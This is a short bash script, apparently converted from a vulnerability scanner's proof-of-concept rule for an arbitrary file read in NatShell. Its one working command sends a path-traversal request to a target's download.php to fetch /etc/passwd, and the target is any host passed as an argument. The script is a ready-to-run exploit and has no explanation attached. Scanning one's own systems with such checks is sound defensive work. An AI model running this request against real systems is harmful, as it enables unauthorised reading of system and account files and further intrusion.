#!/bin/bash
# Converted from pocs\natshell-arbitrary-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/download.php?file=../../../../../etc/passwd"
